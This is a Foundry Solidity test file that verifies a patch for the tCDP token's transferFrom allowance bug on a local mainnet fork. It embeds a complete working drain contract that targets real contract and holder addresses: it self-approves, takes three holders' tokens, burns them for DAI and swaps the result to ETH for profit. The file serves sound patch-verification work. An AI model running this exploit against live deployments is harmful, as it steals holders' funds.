// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the tCDP (Apr 2025) transferFrom allowance bug.
//
// The fix (patch/fix.diff): ERC20.transferFrom debits _allowed[from][msg.sender] (the
// allowance the token owner gave the caller) instead of _allowed[msg.sender][to]. The
// patched runtime in patch/runtime/<address>.hex is the patched source (patch/src/tCDP.sol)
// compiled with the on-chain contract's exact compiler settings; it is built by
// crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM Playground
// runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2025-04-tcdp_exp --match-path test/tcdp_patch.sol -vv

address constant P_TCDP = 0xda4C9Ee8373Fd1095379a3Dd457A0c78968aAF03;
address constant P_HOLDER_ONE = 0x5380E20f0bEc4DCf8090Fb2dA0FdC4FE7a6bc023;
address constant P_HOLDER_TWO = 0x1D075f1F543bB09Df4530F44ed21CA50303A65B2;
address constant P_HOLDER_THREE = 0x27f735fEdC57fc1682104d40455d14FB93B21B0c;
address constant P_DAI = 0x6B175474E89094C44Da98b954EedeAC495271d0F;
address constant P_WETH = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;
address constant P_ROUTER = 0x7a250d5630B4cF539739dF2C5dAcb4c659F2488D;

interface ITCDPPatch {
    function approve(address spender, uint256 value) external returns (bool);
    function transfer(address to, uint256 value) external returns (bool);
    function transferFrom(address from, address to, uint256 value) external returns (bool);
    function allowance(address owner, address spender) external view returns (uint256);
    function balanceOf(address owner) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function burn(uint256 amount) external;
}

interface IERC20Patch {
    function approve(address spender, uint256 amount) external returns (bool);
    function balanceOf(address account) external view returns (uint256);
}

interface IRouterPatch {
    function swapExactETHForTokensSupportingFeeOnTransferTokens(
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external payable;
    function swapExactTokensForETHSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;
}

/// The attack from test/tcdp_exp.sol (TCDPDrainAttack), unchanged, under its own name so it
/// can run against both versions.
contract TCDPPatchAttack {
    address payable private immutable profitReceiver;

    receive() external payable {}

    constructor(address payable _profitReceiver) payable {
        profitReceiver = _profitReceiver;
    }

    function run() external {
        address[] memory buyPath = new address[](2);
        buyPath[0] = P_WETH;
        buyPath[1] = P_DAI;
        IRouterPatch(P_ROUTER).swapExactETHForTokensSupportingFeeOnTransferTokens{value: address(this).balance}(
            0, buyPath, address(this), block.timestamp
        );

        IERC20Patch(P_DAI).approve(P_TCDP, type(uint256).max);
        ITCDPPatch(P_TCDP).approve(address(this), type(uint256).max);

        _stealHolderBalance(P_HOLDER_ONE);
        _stealHolderBalance(P_HOLDER_TWO);
        _stealHolderBalance(P_HOLDER_THREE);

        uint256 stolenTcdp = ITCDPPatch(P_TCDP).balanceOf(address(this));
        ITCDPPatch(P_TCDP).burn(stolenTcdp);

        uint256 daiRemainder = IERC20Patch(P_DAI).balanceOf(address(this));
        IERC20Patch(P_DAI).approve(P_ROUTER, daiRemainder);
        address[] memory sellPath = new address[](2);
        sellPath[0] = P_DAI;
        sellPath[1] = P_WETH;
        IRouterPatch(P_ROUTER).swapExactTokensForETHSupportingFeeOnTransferTokens(
            daiRemainder, 0, sellPath, profitReceiver, block.timestamp
        );

        (bool ok,) = profitReceiver.call{value: address(this).balance}("");
        require(ok, "profit transfer failed");
    }

    function _stealHolderBalance(address holder) private {
        uint256 holderBalance = ITCDPPatch(P_TCDP).balanceOf(holder);
        ITCDPPatch(P_TCDP).transferFrom(holder, address(this), holderBalance);
    }
}

contract TcdpPatchTest is Test {
    ITCDPPatch constant TCDP = ITCDPPatch(P_TCDP);
    uint256 constant SEED = 0.1 ether;
    uint256 constant SUPPLY = 2_112_941_787_257_735_085;
    uint256 constant BAL_ONE = 2_101_941_787_257_735_085;
    uint256 constant BAL_TWO = 10_000_000_000_000_000;
    uint256 constant BAL_THREE = 1_000_000_000_000_000;
    string constant PATCHED_RUNTIME = "patch/runtime/0xda4c9ee8373fd1095379a3dd457a0c78968aaf03.hex";

    receive() external payable {}

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 22_364_243);
        vm.label(P_TCDP, "tCDP");
        vm.label(P_HOLDER_ONE, "tCDP Holder One");
        vm.label(P_HOLDER_TWO, "tCDP Holder Two");
        vm.label(P_HOLDER_THREE, "tCDP Holder Three");
    }

    function _applyPatch() internal {
        bytes memory code = vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME)));
        vm.etch(P_TCDP, code);
    }

    function _deployAttack() internal returns (TCDPPatchAttack attack) {
        vm.deal(address(this), SEED);
        // CREATE2: the fork state already has code at this test's first CREATE address
        // (the original test's deployment), which makes a plain `new` hit CreateCollision.
        attack = new TCDPPatchAttack{value: SEED, salt: bytes32(uint256(0x7cdb))}(payable(address(this)));
    }

    function _assertHoldersIntact() internal view {
        assertEq(TCDP.balanceOf(P_HOLDER_ONE), BAL_ONE, "holder one keeps its tCDP");
        assertEq(TCDP.balanceOf(P_HOLDER_TWO), BAL_TWO, "holder two keeps its tCDP");
        assertEq(TCDP.balanceOf(P_HOLDER_THREE), BAL_THREE, "holder three keeps its tCDP");
        assertEq(TCDP.totalSupply(), SUPPLY, "nothing burned");
    }

    /// Control: the unpatched token lets the attack take every holder's tCDP and redeem it.
    function test_vulnerable_drainsHolders() public {
        _assertHoldersIntact();
        TCDPPatchAttack attack = _deployAttack();
        attack.run();
        emit log_named_decimal_uint("vulnerable: attacker ETH after", address(this).balance, 18);
        emit log_named_decimal_uint("vulnerable: tCDP supply after", TCDP.totalSupply(), 18);
        assertEq(TCDP.balanceOf(P_HOLDER_ONE), 0);
        assertEq(TCDP.balanceOf(P_HOLDER_TWO), 0);
        assertEq(TCDP.balanceOf(P_HOLDER_THREE), 0);
        assertEq(TCDP.totalSupply(), 0, "the whole supply was burned");
        assertGt(address(this).balance, 2 ether, "attacker profits ~2 ETH");
    }

    /// The patched token: the same attack reverts on its first transferFrom; holders keep everything.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        TCDPPatchAttack attack = _deployAttack();
        uint256 attackEthBefore = address(attack).balance; // the seed (plus any dust already at its address)
        vm.expectRevert(bytes(""));
        attack.run();
        _assertHoldersIntact();
        assertEq(TCDP.balanceOf(address(attack)), 0, "attack contract got no tCDP");
        assertEq(address(attack).balance, attackEthBefore, "attack contract only has its seed");
        assertEq(address(this).balance, 0, "no profit");
        emit log_named_decimal_uint("patched: holder one tCDP", TCDP.balanceOf(P_HOLDER_ONE), 18);
        emit log_named_decimal_uint("patched: total supply", TCDP.totalSupply(), 18);
    }

    /// Self-approval no longer lets anyone pull another holder's tokens, even one at a time.
    function test_patched_selfApprovalGrantsNothing() public {
        _applyPatch();
        address mallory = makeAddr("mallory");
        vm.startPrank(mallory);
        TCDP.approve(mallory, type(uint256).max);
        vm.expectRevert(bytes(""));
        TCDP.transferFrom(P_HOLDER_TWO, mallory, 1);
        vm.stopPrank();
        assertEq(TCDP.balanceOf(P_HOLDER_TWO), BAL_TWO);
        assertEq(TCDP.balanceOf(mallory), 0);
    }

    /// Honest ERC-20 use works: an approved spender moves the owner's tokens to a third party
    /// within the allowance, the allowance is spent, and overspending reverts.
    /// (On the original code this flow reverts: it would debit _allowed[spender][recipient] = 0.)
    function test_patched_approvedSpenderTransferFrom() public {
        _applyPatch();
        address spender = makeAddr("spender");
        address recipient = makeAddr("recipient");

        vm.prank(P_HOLDER_TWO);
        TCDP.approve(spender, 0.006 ether);

        vm.prank(spender);
        assertTrue(TCDP.transferFrom(P_HOLDER_TWO, recipient, 0.004 ether));
        assertEq(TCDP.balanceOf(recipient), 0.004 ether, "recipient credited");
        assertEq(TCDP.balanceOf(P_HOLDER_TWO), BAL_TWO - 0.004 ether, "owner debited");
        assertEq(TCDP.allowance(P_HOLDER_TWO, spender), 0.002 ether, "allowance spent");

        vm.prank(spender);
        vm.expectRevert(bytes(""));
        TCDP.transferFrom(P_HOLDER_TWO, recipient, 0.003 ether); // over the remaining 0.002

        vm.prank(P_HOLDER_THREE);
        assertTrue(TCDP.transfer(recipient, BAL_THREE));
        assertEq(TCDP.balanceOf(recipient), 0.005 ether, "plain transfer still works");
        assertEq(TCDP.totalSupply(), SUPPLY, "supply unchanged");
    }

    /// The same honest flow on the ORIGINAL code reverts: the bug also broke legitimate transferFrom.
    function test_vulnerable_approvedSpenderTransferFromReverts() public {
        address spender = makeAddr("spender");
        address recipient = makeAddr("recipient");
        vm.prank(P_HOLDER_TWO);
        TCDP.approve(spender, 0.006 ether);
        vm.prank(spender);
        vm.expectRevert(bytes(""));
        TCDP.transferFrom(P_HOLDER_TWO, recipient, 0.004 ether);
    }
}
